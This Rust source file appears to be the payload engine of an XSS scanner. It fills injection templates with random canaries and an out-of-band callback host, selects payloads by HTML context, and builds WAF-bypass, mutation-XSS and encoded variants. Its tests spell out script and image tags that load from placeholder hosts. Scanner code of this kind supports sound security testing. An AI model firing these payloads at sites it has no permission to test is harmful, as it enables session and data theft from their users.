use rand::Rng;
use std::path::Path;

use crate::payloads::encoder::{self, EncodingType};
use crate::payloads::host::{DEFAULT_PAYLOAD_HOST, OAST_PLACEHOLDER};
use crate::payloads::store::PayloadStore;
use crate::scanner::traits::HtmlContext;

pub struct PayloadEngine {
    store: PayloadStore,
    /// Replaces `{{OAST}}` in payloads: `--oast-domain`, or
    /// `DEFAULT_PAYLOAD_HOST` without one (see `payloads::host`).
    payload_host: String,
}

#[derive(Debug, Clone)]
pub struct GeneratedPayload {
    pub canary: String,
    pub payload: String,
    pub raw_payload: String,
    pub encoding: EncodingType,
}

impl PayloadEngine {
    pub fn new(custom_wordlist: Option<&Path>, oast_domain: Option<&str>) -> Self {
        Self {
            store: PayloadStore::load(custom_wordlist),
            payload_host: oast_domain.unwrap_or(DEFAULT_PAYLOAD_HOST).to_string(),
        }
    }

    /// The host that `{{OAST}}` becomes in this engine's payloads.
    pub fn payload_host(&self) -> &str {
        &self.payload_host
    }

    /// Fills a payload template's placeholders.
    fn fill(&self, template: &str, canary: &str) -> String {
        template
            .replace(OAST_PLACEHOLDER, &self.payload_host)
            .replace("{{CANARY}}", canary)
    }

    pub fn generate_canary() -> String {
        let mut rng = rand::thread_rng();
        let chars: Vec<char> = "abcdefghijklmnopqrstuvwxyz0123456789".chars().collect();
        let canary: String = (0..8).map(|_| chars[rng.gen_range(0..chars.len())]).collect();
        format!("fxss{canary}")
    }

    /// Generate a single canary-only probe to test if a parameter reflects at all.
    /// This is much cheaper than sending all payloads.
    pub fn reflection_probe(&self) -> GeneratedPayload {
        let canary = Self::generate_canary();
        GeneratedPayload {
            canary: canary.clone(),
            payload: canary.clone(),
            raw_payload: canary,
            encoding: EncodingType::None,
        }
    }

    /// Generate targeted payloads based on detected context. Much smaller set than full expansion.
    pub fn reflected_payloads_for_context(&self, context: &HtmlContext) -> Vec<GeneratedPayload> {
        let all = self.store.all_reflected();
        let filtered = self.select_payloads_for_context(Some(context), &all);
        // Only use None encoding for targeted payloads - context already tells us what works
        filtered
            .iter()
            .map(|p| {
                let canary = Self::generate_canary();
                let with_canary = self.fill(p, &canary);
                GeneratedPayload {
                    canary,
                    payload: with_canary.clone(),
                    raw_payload: with_canary,
                    encoding: EncodingType::None,
                }
            })
            .collect()
    }

    /// Full payload set with encodings - used as fallback when context is unknown
    pub fn reflected_payloads(&self, context: Option<&HtmlContext>) -> Vec<GeneratedPayload> {
        let base_payloads = self.select_payloads_for_context(context, &self.store.all_reflected());
        // Limit to top payloads with minimal encodings for speed
        let top_payloads: Vec<&str> = base_payloads.into_iter().take(20).collect();
        self.expand_with_encodings(&top_payloads)
    }

    pub fn stored_payloads(&self, context: Option<&HtmlContext>) -> Vec<GeneratedPayload> {
        let base_payloads = self.select_payloads_for_context(context, &self.store.all_stored());
        let top_payloads: Vec<&str> = base_payloads.into_iter().take(10).collect();
        self.expand_with_encodings(&top_payloads)
    }

    pub fn dom_payloads(&self) -> Vec<GeneratedPayload> {
        self.store
            .all_dom()
            .into_iter()
            .map(|p| {
                let canary = Self::generate_canary();
                let payload = self.fill(p, &canary);
                GeneratedPayload {
                    canary,
                    payload: payload.clone(),
                    raw_payload: payload,
                    encoding: EncodingType::None,
                }
            })
            .collect()
    }

    pub fn blind_payloads(&self, callback_url: &str) -> Vec<GeneratedPayload> {
        self.store
            .all_blind()
            .into_iter()
            .map(|p| {
                let canary = Self::generate_canary();
                let payload = self.fill(&p.replace("{{CALLBACK}}", callback_url), &canary);
                GeneratedPayload {
                    canary,
                    payload: payload.clone(),
                    raw_payload: payload,
                    encoding: EncodingType::None,
                }
            })
            .collect()
    }

    fn select_payloads_for_context<'a>(
        &self,
        context: Option<&HtmlContext>,
        all_payloads: &[&'a str],
    ) -> Vec<&'a str> {
        let mut selected: Vec<&'a str> = match context {
            Some(HtmlContext::AttributeValue { quote, .. }) => {
                let break_char = match quote {
                    '"' => "\"",
                    '\'' => "'",
                    _ => "\"",
                };
                all_payloads
                    .iter()
                    .filter(|p| {
                        p.contains(break_char)
                            || p.contains("onmouseover")
                            || p.contains("onfocus")
                            || p.contains("autofocus")
                            || p.contains("onclick")
                            || p.contains("onerror")
                            || p.contains("onload")
                            || p.contains("><")  // tag breaking
                    })
                    .copied()
                    .collect()
            }
            Some(HtmlContext::UnquotedAttributeValue { .. }) => {
                all_payloads
                    .iter()
                    .filter(|p| {
                        p.contains(" on") || p.contains("><") || p.contains("autofocus")
                            || p.contains("onerror") || p.contains("onload")
                    })
                    .copied()
                    .collect()
            }
            Some(HtmlContext::ScriptBlock) | Some(HtmlContext::ScriptString { .. }) => {
                all_payloads
                    .iter()
                    .filter(|p| {
                        p.contains("</script>")
                            || p.contains("alert")
                            || p.contains("eval")
                            || p.contains("confirm")
                            || p.contains("prompt")
                            || p.contains("onerror")
                            || p.contains(";")       // statement injection
                            || p.contains("throw")
                    })
                    .copied()
                    .collect()
            }
            Some(HtmlContext::TemplateLiteral) => {
                all_payloads
                    .iter()
                    .filter(|p| {
                        p.contains("${") || p.contains("`") || p.contains("alert")
                            || p.contains("</script>")
                    })
                    .copied()
                    .collect()
            }
            Some(HtmlContext::Comment) => all_payloads
                .iter()
                .filter(|p| p.contains("-->") || p.contains("--!>") || p.contains("<"))
                .copied()
                .collect(),
            _ => all_payloads.to_vec(),
        };

        // If filtering was too aggressive (fewer than 5 results), fall back to all payloads
        if selected.len() < 5 {
            selected = all_payloads.to_vec();
        }

        selected
    }

    /// WAF bypass payloads — exotic event handlers, parser abuse, obfuscation
    pub fn waf_bypass_payloads(&self) -> Vec<GeneratedPayload> {
        self.store
            .all_waf_bypass()
            .into_iter()
            .map(|p| {
                let canary = Self::generate_canary();
                let payload = self.fill(p, &canary);
                GeneratedPayload {
                    canary,
                    payload: payload.clone(),
                    raw_payload: payload,
                    encoding: EncodingType::None,
                }
            })
            .collect()
    }

    /// Mutation XSS payloads — parser differential, DOMPurify bypass, namespace confusion
    pub fn mxss_payloads(&self) -> Vec<GeneratedPayload> {
        self.store
            .all_mxss()
            .into_iter()
            .map(|p| {
                let canary = Self::generate_canary();
                let payload = self.fill(p, &canary);
                GeneratedPayload {
                    canary,
                    payload: payload.clone(),
                    raw_payload: payload,
                    encoding: EncodingType::None,
                }
            })
            .collect()
    }

    /// Payloads with encoding chains applied — for WAF bypass attempts
    pub fn chain_encoded_payloads(&self, context: Option<&HtmlContext>) -> Vec<GeneratedPayload> {
        let base = self.select_payloads_for_context(context, &self.store.all_reflected());
        let chains = encoder::evasion_chains();
        let mut result = Vec::new();

        // Take top 10 payloads, apply each chain
        for payload in base.iter().take(10) {
            let canary = Self::generate_canary();
            let with_canary = self.fill(payload, &canary);

            for chain in &chains {
                let encoded = chain.apply(&with_canary);
                result.push(GeneratedPayload {
                    canary: canary.clone(),
                    payload: encoded,
                    raw_payload: with_canary.clone(),
                    encoding: EncodingType::None,
                });
            }
        }

        result
    }

    fn expand_with_encodings(&self, base_payloads: &[&str]) -> Vec<GeneratedPayload> {
        let encodings = encoder::all_encodings();
        let mut result = Vec::new();

        for payload in base_payloads {
            let canary = Self::generate_canary();
            let with_canary = self.fill(payload, &canary);

            for &encoding in &encodings {
                let encoded = encoder::apply_encoding(&with_canary, encoding);
                result.push(GeneratedPayload {
                    canary: canary.clone(),
                    payload: encoded,
                    raw_payload: with_canary.clone(),
                    encoding,
                });
            }
        }

        result
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use regex::Regex;

    const OAST: &str = "oast.example.com";

    /// Hosts a payload names after `//` (URLs and scheme-relative URLs). An
    /// XML namespace identifier (`xmlns="http://…"`) is skipped: browsers
    /// never fetch it.
    fn hosts_in(payload: &str) -> Vec<String> {
        let re = Regex::new(r"//([A-Za-z0-9.\-]+)").unwrap();
        re.captures_iter(payload)
            .filter_map(|c| {
                let m = c.get(1).unwrap();
                let before = &payload[..c.get(0).unwrap().start()];
                let namespace =
                    before.ends_with("xmlns=\"http:") || before.ends_with("xmlns='http:");
                let host = m.as_str().to_ascii_lowercase();
                (host.contains('.') && !namespace).then_some(host)
            })
            .collect()
    }

    /// Every built-in payload template, filled by `engine`.
    fn all_filled(engine: &PayloadEngine) -> Vec<(&'static str, String)> {
        let s = &engine.store;
        let sets: [(&'static str, &Vec<String>); 7] = [
            ("reflected", &s.reflected),
            ("stored", &s.stored),
            ("dom", &s.dom),
            ("blind", &s.blind),
            ("polyglot", &s.polyglot),
            ("waf_bypass", &s.waf_bypass),
            ("mxss", &s.mxss),
        ];
        let mut out = Vec::new();
        for (name, set) in sets {
            for template in set {
                // Blind payloads take the operator's own callback URL.
                let t = template.replace("{{CALLBACK}}", "http://callback.invalid:8844");
                out.push((name, engine.fill(&t, "fxsstest0001")));
            }
        }
        out
    }

    #[test]
    fn hosts_in_finds_urls_and_skips_namespaces() {
        assert_eq!(
            hosts_in("<script src=//a.example.com></script>"),
            vec!["a.example.com"]
        );
        assert_eq!(
            hosts_in("fetch('https://b.example.org/x')"),
            vec!["b.example.org"]
        );
        assert!(hosts_in(r#"<svg xmlns="http://www.w3.org/2000/svg">"#).is_empty());
        assert!(hosts_in("alert(1)//").is_empty());
    }

    #[test]
    fn built_in_payloads_name_only_invalid_hosts_by_default() {
        let engine = PayloadEngine::new(None, None);
        assert_eq!(engine.payload_host(), DEFAULT_PAYLOAD_HOST);
        let mut external = 0;
        for (set, payload) in all_filled(&engine) {
            for placeholder in [OAST_PLACEHOLDER, "{{CANARY}}", "{{CALLBACK}}"] {
                assert!(
                    !payload.contains(placeholder),
                    "{set}: {placeholder} left in {payload}"
                );
            }
            for host in hosts_in(&payload) {
                assert!(host.ends_with(".invalid"), "{set}: {payload} names {host}");
                external += 1;
            }
        }
        // The external-resource payloads are still there, just harmless.
        assert!(external > 0);
    }

    #[test]
    fn no_payload_names_a_registrable_example_domain_from_before() {
        let engine = PayloadEngine::new(None, Some(OAST));
        for (set, payload) in all_filled(&engine) {
            for old in ["evil.com", "attacker.com"] {
                assert!(!payload.contains(old), "{set}: {payload}");
            }
        }
    }

    #[test]
    fn oast_domain_is_used_where_a_payload_loads_a_resource() {
        let engine = PayloadEngine::new(None, Some(OAST));
        let mut oast_hosts = 0;
        for (set, payload) in all_filled(&engine) {
            for host in hosts_in(&payload) {
                let ok = host.ends_with(".invalid") || host.ends_with(&format!(".{OAST}"));
                assert!(ok, "{set}: {payload} names {host}");
                if host.ends_with(OAST) {
                    // Only payloads that can persist use the callback domain;
                    // reflection-only payloads keep .invalid.
                    assert_ne!(set, "reflected", "{payload}");
                    assert_eq!(host, format!("fxsstest0001.{OAST}"));
                    oast_hosts += 1;
                }
            }
        }
        assert!(oast_hosts > 0);
    }

    #[test]
    fn stored_scan_sends_the_external_script_payload_with_its_canary() {
        let engine = PayloadEngine::new(None, Some(OAST));
        let found = engine
            .stored_payloads(None)
            .into_iter()
            .any(|gp| gp.raw_payload == format!("<script src=//{}.{OAST}></script>", gp.canary));
        assert!(found);

        let engine = PayloadEngine::new(None, None);
        let found = engine.stored_payloads(None).into_iter().any(|gp| {
            gp.raw_payload
                == format!(
                    "<script src=//{}.{DEFAULT_PAYLOAD_HOST}></script>",
                    gp.canary
                )
        });
        assert!(found);
    }

    #[test]
    fn custom_wordlist_can_use_the_oast_placeholder() {
        let dir = std::env::temp_dir().join(format!("fastxss-wordlist-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("custom.txt");
        std::fs::write(&path, "# comment\n<img src=//{{OAST}}/{{CANARY}}.png>\n").unwrap();

        let engine = PayloadEngine::new(Some(&path), Some(OAST));
        let found = engine
            .dom_payloads()
            .into_iter()
            .any(|gp| gp.payload == format!("<img src=//{OAST}/{}.png>", gp.canary));
        let _ = std::fs::remove_dir_all(&dir);
        assert!(found);
    }
}
